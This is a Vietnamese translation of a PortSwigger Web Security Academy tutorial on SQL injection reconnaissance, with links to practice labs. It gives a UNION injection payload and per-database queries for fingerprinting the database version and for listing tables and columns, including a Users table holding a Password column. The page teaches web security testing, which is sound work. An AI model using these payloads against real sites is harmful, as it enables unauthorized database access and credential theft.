LINK: https://portswigger.net/web-security/sql-injection/examining-the-database

# Khám phá cơ sở dữ liệu trong các cuộc tấn công SQL injection

Để khai thác các lỗ hổng SQL injection, thường cần phải tìm hiểu thông tin về cơ sở dữ liệu. Điều này bao gồm:
* 1. Loại và phiên bản của phần mềm cơ sở dữ liệu.
* 2. Các bảng và các cột mà cơ sở dữ liệu chứa.

### 1. Truy vấn loại và phiên bản cơ sở dữ liệu

Bạn có thể xác định cả loại và phiên bản của cơ sở dữ liệu bằng cách inject các truy vấn đặc thù cho từng hệ quản trị cơ sở dữ liệu để xem truy vấn nào hoạt động.

Sau đây là một số truy vấn dùng để xác định phiên bản cơ sở dữ liệu cho một số hệ quản trị phổ biến:

|**Database type**|**Query**|
|:--:|:---|
|Microsoft, MySQL|`SELECT @@version`|
|Oracle|`SELECT * FROM v$version`|
|PostgreSQL|`SELECT version()`|

Ví dụ, bạn có thể sử dụng một cuộc tấn công UNION với dữ liệu đầu vào sau:
```
' UNION SELECT @@version--
```
Truy vấn này có thể trả về kết quả như sau. Trong trường hợp này, bạn có thể xác nhận rằng cơ sở dữ liệu là Microsoft SQL Server và xem được phiên bản đang được sử dụng:
```
Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64)
Mar 18 2018 09:11:49
Copyright (c) Microsoft Corporation
Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor)
```

#### LAB PRACTITIONER
[SQL injection attack, querying the database type and version on Oracle ->](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle)

#### LAB PRACTITIONER
[SQL injection attack, querying the database type and version on MySQL and Microsoft ->](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft)

### 2. Liệt kê nội dung của cơ sở dữ liệu

Hầu hết các loại cơ sở dữ liệu (ngoại trừ Oracle) đều có một tập các view gọi là information schema. Tập này cung cấp thông tin về cơ sở dữ liệu.

Ví dụ, bạn có thể truy vấn `information_schema.tables` để liệt kê các bảng trong cơ sở dữ liệu:
```
SELECT * FROM information_schema.tables
```
Truy vấn này trả về kết quả tương tự như sau:
```
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  TABLE_TYPE
=====================================================
MyDatabase     dbo           Products    BASE TABLE
MyDatabase     dbo           Users       BASE TABLE
MyDatabase     dbo           Feedback    BASE TABLE
```
Kết quả này cho thấy có ba bảng, có tên là Products, Users và Feedback.

Sau đó, bạn có thể truy vấn `information_schema.columns` để liệt kê các cột trong từng bảng cụ thể:
```
SELECT * FROM information_schema.columns WHERE table_name = 'Users'
```
This returns output like the following:
```
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  COLUMN_NAME  DATA_TYPE
=================================================================
MyDatabase     dbo           Users       UserId       int
MyDatabase     dbo           Users       Username     varchar
MyDatabase     dbo           Users       Password     varchar
```
Kết quả này hiển thị các cột trong bảng được chỉ định và kiểu dữ liệu của từng cột.

#### LAB PRACTITIONER
[SQL injection attack, listing the database contents on non-Oracle databases ->](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)

### Liệt kê nội dung của cơ sở dữ liệu Oracle
Trên Oracle, bạn có thể tìm thông tin tương tự như sau:
* Bạn có thể liệt kê các bảng bằng cách truy vấn `all_tables`:
```
SELECT * FROM all_tables
```
* Bạn có thể liệt kê các cột bằng cách truy vấn `all_tab_columns`:
```
SELECT * FROM all_tab_columns WHERE table_name = 'USERS'
```

#### LAB PRACTITIONER
[SQL injection attack, listing the database contents on Oracle](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle)
